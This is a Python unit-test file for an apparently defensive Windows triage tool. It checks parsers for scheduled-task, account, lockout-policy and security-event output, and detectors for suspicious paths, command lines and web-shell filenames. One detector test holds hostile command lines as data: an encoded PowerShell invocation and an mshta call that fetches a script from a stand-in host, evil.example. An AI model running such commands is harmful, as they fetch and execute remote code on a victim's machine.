"""系统命令输出解析器单测：schtasks CSV / net localgroup / net accounts / wevtutil XML。

fixture 文本取自中文 Windows 真实输出格式，另备一份英文表头验证兼容性。
"""
import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from wintriage import util  # noqa: E402
from wintriage.modules import account, eventlog, persist  # noqa: E402

# ---- schtasks /query /v /fo csv（中文表头，截取关键列） --------------------
SCHTASKS_CSV_CN = (
    '"主机名","任务名","下次运行时间","模式","登录状态","上次运行时间","上次结果",'
    '"创建者","要运行的任务","起始于"\r\n'
    '"PC","\\MyTask","2026/8/18 8:58:20","就绪","只使用交互方式",'
    '"2024/12/31 13:41:50","0","N/A","C:\\Users\\faze\\AppData\\Local\\Temp\\a.exe","N/A"\r\n'
    '"PC","\\Microsoft\\Windows\\Upd","N/A","就绪","交互/后台",'
    '"2024/12/31 13:41:50","0","Microsoft Corporation",'
    '"C:\\Windows\\system32\\svchost.exe -k netsvcs","N/A"\r\n'
)

# 英文表头（英文版 Windows）
SCHTASKS_CSV_EN = (
    '"HostName","TaskName","Next Run Time","Status","Logon Mode",'
    '"Last Run Time","Last Result","Author","Task To Run","Start In"\r\n'
    '"PC","\\MyTask","8/18/2026 8:58:20 AM","Ready","Interactive only",'
    '"12/31/2024 1:41:50 PM","0","N/A","C:\\Temp\\a.exe","N/A"\r\n'
)

# ---- net localgroup administrators（中文输出） -----------------------------
NET_LOCALGROUP_CN = (
    "别名     administrators\r\n"
    "注释     管理员对计算机/域有不受限制的完全访问权\r\n"
    "\r\n"
    "成员\r\n"
    "\r\n"
    "-------------------------------------------------------------------------------\r\n"
    "Administrator\r\n"
    "faze\r\n"
    "命令成功完成。\r\n"
)

# ---- net accounts（中文输出） ----------------------------------------------
NET_ACCOUNTS_CN = (
    "强制用户在时间到期之后多久必须注销?:     从不\r\n"
    "密码最短使用期限(天):                    0\r\n"
    "密码最长使用期限(天):                    42\r\n"
    "密码长度最小值:                          0\r\n"
    "保持的密码历史记录长度:                  None\r\n"
    "锁定阈值:                                从不\r\n"
    "锁定持续时间(分):                        10\r\n"
    "锁定观测窗口(分):                        10\r\n"
    "计算机角色:                              WORKSTATION\r\n"
    "命令成功完成。\r\n"
)

# ---- wevtutil /f:xml（4625 + 4624 各一条，带命名空间） ----------------------
WEVTUTIL_XML = (
    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
    "<System>"
    '<Provider Name="Microsoft-Windows-Security-Auditing"/>'
    "<EventID Qualifiers=\"\">4625</EventID>"
    '<TimeCreated SystemTime="2026-08-18T01:00:00.000Z"/>'
    "</System>"
    "<EventData>"
    '<Data Name="TargetUserName">admin</Data>'
    '<Data Name="LogonType">10</Data>'
    '<Data Name="IpAddress">192.0.2.10</Data>'
    "</EventData>"
    "</Event>\r\n"
    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
    "<System>"
    '<Provider Name="Microsoft-Windows-Security-Auditing"/>'
    "<EventID Qualifiers=\"\">4624</EventID>"
    '<TimeCreated SystemTime="2026-08-18T02:00:00.000Z"/>'
    "</System>"
    "<EventData>"
    '<Data Name="TargetUserName">faze</Data>'
    '<Data Name="LogonType">10</Data>'
    '<Data Name="IpAddress">198.51.100.7</Data>'
    "</EventData>"
    "</Event>\r\n"
)


class TestSchtasksParser(unittest.TestCase):
    def test_cn_header(self):
        tasks = persist.parse_schtasks_csv(SCHTASKS_CSV_CN)
        self.assertEqual(len(tasks), 2)
        self.assertEqual(tasks[0]["taskname"], "\\MyTask")
        self.assertEqual(tasks[0]["author"], "N/A")
        self.assertEqual(tasks[0]["tasktorun"],
                         r"C:\Users\faze\AppData\Local\Temp\a.exe")
        self.assertEqual(tasks[0]["nextrun"], "2026/8/18 8:58:20")
        self.assertEqual(tasks[1]["author"], "Microsoft Corporation")

    def test_en_header(self):
        tasks = persist.parse_schtasks_csv(SCHTASKS_CSV_EN)
        self.assertEqual(len(tasks), 1)
        self.assertEqual(tasks[0]["taskname"], "\\MyTask")
        self.assertEqual(tasks[0]["tasktorun"], r"C:\Temp\a.exe")
        self.assertEqual(tasks[0]["nextrun"], "8/18/2026 8:58:20 AM")

    def test_empty(self):
        self.assertEqual(persist.parse_schtasks_csv(""), [])


class TestNetParsers(unittest.TestCase):
    def test_net_localgroup_members(self):
        members = account.parse_net_localgroup(NET_LOCALGROUP_CN)
        self.assertEqual(members, ["Administrator", "faze"])

    def test_net_accounts_fields(self):
        parsed = account.parse_net_accounts(NET_ACCOUNTS_CN)
        self.assertEqual(account._net_accounts_value(parsed, "lockout"), "从不")
        self.assertEqual(account._net_accounts_value(parsed, "min_len"), "0")
        self.assertEqual(account._net_accounts_value(parsed, "max_age"), "42")


class TestWevtutilParser(unittest.TestCase):
    def test_parse_events(self):
        events = eventlog.parse_events_xml(WEVTUTIL_XML)
        self.assertEqual(len(events), 2)
        self.assertEqual(events[0]["event_id"], "4625")
        self.assertEqual(events[0]["ip"], "192.0.2.10")
        self.assertEqual(events[0]["user"], "admin")
        self.assertEqual(events[0]["logon_type"], "10")
        self.assertEqual(events[1]["event_id"], "4624")

    def test_parse_empty_and_truncated(self):
        self.assertEqual(eventlog.parse_events_xml(""), [])
        # 截断的 XML 不抛异常，保留完整部分
        truncated = WEVTUTIL_XML[:len(WEVTUTIL_XML) // 2]
        events = eventlog.parse_events_xml(truncated)
        self.assertIsInstance(events, list)


class TestUtil(unittest.TestCase):
    def test_entropy(self):
        self.assertLess(util.shannon_entropy(b"aaaaaaaa"), 0.1)
        # 均匀分布的 256 字节熵为 8
        self.assertAlmostEqual(util.shannon_entropy(bytes(range(256)) * 4), 8.0)
        self.assertEqual(util.shannon_entropy(b""), 0.0)

    def test_extract_exe_path(self):
        self.assertEqual(
            util.extract_exe_path(r'"C:\Program Files\a b\tool.exe" /x'),
            r"C:\Program Files\a b\tool.exe")
        self.assertEqual(
            util.extract_exe_path(r"C:\Windows\system32\svchost.exe -k netsvcs"),
            r"C:\Windows\system32\svchost.exe")
        self.assertIsNone(util.extract_exe_path("svchost.exe -k netsvcs"))
        self.assertIsNone(util.extract_exe_path(""))
        self.assertIsNone(util.extract_exe_path(None))

    def test_risky_path(self):
        temp_exe = os.path.join(os.environ.get("TEMP", r"C:\Temp"), "a.exe")
        self.assertTrue(util.is_risky_path(temp_exe))
        self.assertTrue(util.is_risky_path(r"C:\ProgramData\evil\a.exe"))
        self.assertFalse(util.is_risky_path(r"C:\Windows\System32\svchost.exe"))
        self.assertTrue(util.is_system32_path(r"C:\Windows\System32\svchost.exe"))

    def test_suspicious_cmdline(self):
        hits = util.match_suspicious_cmdline("powershell.exe -enc SQBFAFgA")
        self.assertTrue(any("-enc" in h for h in hits))
        hits = util.match_suspicious_cmdline("mshta http://evil.example/x.hta")
        self.assertTrue(any("mshta" in h for h in hits))
        self.assertEqual(
            util.match_suspicious_cmdline(
                r"C:\Windows\system32\svchost.exe -k netsvcs"), [])

    def test_web_script_suffix(self):
        self.assertTrue(util.is_web_script("shell.php"))
        self.assertTrue(util.is_web_script("shell.php.txt"))   # 双后缀变体
        self.assertTrue(util.is_web_script("a.ASPX"))
        self.assertFalse(util.is_web_script("readme.txt"))
        self.assertEqual(util.script_family("a.pHp5"), "php")
        self.assertEqual(util.script_family("a.aspx.jpg"), "asp")


if __name__ == "__main__":
    unittest.main()
